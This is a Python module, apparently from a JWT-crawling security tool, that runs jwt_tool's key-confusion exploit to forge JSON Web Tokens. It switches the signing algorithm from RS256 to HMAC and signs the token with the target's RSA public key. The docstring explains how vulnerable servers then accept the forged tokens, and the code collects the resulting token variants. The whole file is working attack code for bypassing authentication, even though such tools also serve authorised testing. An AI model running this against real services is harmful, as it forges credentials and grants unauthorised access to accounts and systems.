#!/usr/bin/env python3
"""
key_confusion_attack.py - Algorithm confusion (key confusion) attack via jwt_tool.

Exploits servers that trust the JWT `alg` header without validation:
1. Change alg from RS256 to HS256/HS384/HS512
2. Sign the token using HMAC with the target's RSA public key as the secret
3. Vulnerable servers accept it because they use the public key for HMAC verification

Uses jwt_tool's -X k (key confusion) exploit mode with -pk to specify the public key.
"""

import logging
import os
import re
import subprocess
from typing import List, Tuple

logger = logging.getLogger("jwt_crawler")

# Same regex used by jwt_tool_wrapper to extract JWT tokens from output
ATTACK_JWT_REGEX = re.compile(
    r'(ey[A-Za-z0-9_-]{10,})\.(ey[A-Za-z0-9_-]{10,})\.([A-Za-z0-9_-]*)'
)

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))


def run_key_confusion_attack(
    token: str, pubkey_pem_path: str
) -> List[Tuple[str, str]]:
    """
    Generate algorithm confusion variants of a JWT using jwt_tool.

    Runs jwt_tool with -X k (key confusion) and -pk (public key path)
    to produce tokens where the alg is switched to HMAC and signed
    with the target's RSA public key.

    Args:
        token: Original JWT string (header.payload.signature)
        pubkey_pem_path: Path to the target's RSA public key in PEM format

    Returns:
        List of (mutated_token, label) tuples
    """
    results: List[Tuple[str, str]] = []

    if not os.path.isfile(pubkey_pem_path):
        logger.error(f"Public key file not found: {pubkey_pem_path}")
        return results

    jwt_tool_path = os.path.join(os.path.dirname(SCRIPT_DIR), "tools", "jwt_tool.py")

    if not os.path.exists(jwt_tool_path):
        logger.error(f"jwt_tool.py not found at {jwt_tool_path}")
        return results

    cmd = [
        "python3", jwt_tool_path, "--bare",
        token,
        "-X", "k",
        "-pk", pubkey_pem_path,
    ]

    try:
        result = subprocess.run(
            cmd,
            capture_output=True,
            text=True,
            timeout=300,
            check=False,
        )

        out = result.stdout
        err = result.stderr

        seen = set()
        for m in ATTACK_JWT_REGEX.finditer(out):
            cand = m.group(0)
            if cand != token and cand not in seen:
                results.append((cand, "key_confusion"))
                seen.add(cand)

        if results:
            logger.debug(
                f"jwt_tool key confusion generated {len(results)} variant(s) "
                f"using key {pubkey_pem_path}"
            )
        else:
            logger.debug(
                f"jwt_tool key confusion produced no variants "
                f"(exit={result.returncode})"
            )
            if err and err.strip():
                logger.debug(f"  stderr: {err.strip()[:300]}")

    except subprocess.TimeoutExpired:
        logger.warning("jwt_tool key confusion timed out (>5min)")
    except Exception as e:
        logger.error(f"jwt_tool key confusion failed: {e}")

    return results
